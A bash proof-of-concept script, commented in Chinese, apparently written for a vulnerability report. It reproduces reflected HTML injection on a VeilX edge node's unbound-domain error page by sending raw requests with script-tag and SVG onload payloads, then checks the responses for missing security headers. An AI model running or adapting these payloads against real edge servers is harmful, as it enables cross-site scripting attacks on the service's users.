#!/usr/bin/env bash
# VeilX 边缘「域名未绑定」错误页反射型 HTML 注入 复现脚本
# 用法: bash veilx_unbound_host_reflect.sh <edge_ip> [sni_host]
set -u
IP="${1:?edge ip}"
SNI="${2:-www.bghz.cc}"
FAKE_HOST="zzq.example.com"
UA="Mozilla/5.0"

raw() { # $1 = raw request path+query (no spaces allowed, use %20)
  timeout 15 bash -c "printf 'GET $1 HTTP/1.1\r\nHost: ${FAKE_HOST}\r\nUser-Agent: ${UA}\r\nConnection: close\r\n\r\n' | openssl s_client -quiet -connect ${IP}:443 -servername ${SNI} -verify_quiet 2>/dev/null"
}

echo "=== [A] 路径反射：/ 后直接跟 script 标签 ==="
A=$(raw '/<script>alert(1)</script>')
echo "$A" | head -1
echo "$A" | grep -a 'class="v">/' | head -2
if echo "$A" | grep -aq '<span class="v">/<script>alert(1)</script></span>'; then
  echo "[+] A 成立：Request-URI 未转义落进 span"
else
  echo "[-] A 未命中：检查 IP 是否可达 / SNI 是否被该节点接纳 / 是否被出口 IP 封禁"
fi

echo
echo "=== [B] query 反射：闭合 span 注入 SVG onload ==="
B=$(raw '/?a=%22%3E%3Csvg/onload=alert(1)%3E')
# 注意：上面是 URL 编码形式，服务端不解码，故需用不编码的原始请求；下面直接用 GB/ASCII 原字符重发
B=$(raw '/?a="><svg/onload=alert(1)>')
echo "$B" | head -1
echo "$B" | grep -a 'class="v">/?a=' | head -2
if echo "$B" | grep -aq '<svg/onload=alert(1)>'; then
  echo "[+] B 成立：query 未转义"
else
  echo "[-] B 未命中"
fi

echo
echo "=== [C] 阴性对照：百分号编码不被解码 ==="
C=$(raw '/%3Cscript%3Ealert(1)%3C/script%3E')
echo "$C" | head -1
echo "$C" | grep -a 'class="v">/' | head -2
if echo "$C" | grep -aq '%3Cscript%3E'; then
  echo "[+] C 成立：确认服务端不解码，浏览器地址栏直输 %3C 打不出标签"
fi

echo
echo "=== 响应头安全检查（应无 CSP / 无 X-Content-Type-Options）==="
A=$(raw '/')
echo "$A" | sed -n '1,12p' | grep -aiE '^(HTTP/|server:|content-type:|content-security-policy:|x-content-type-options:|node-app-id:|l-request-id:)'
echo "$A" | grep -a 'label-ip' | head -2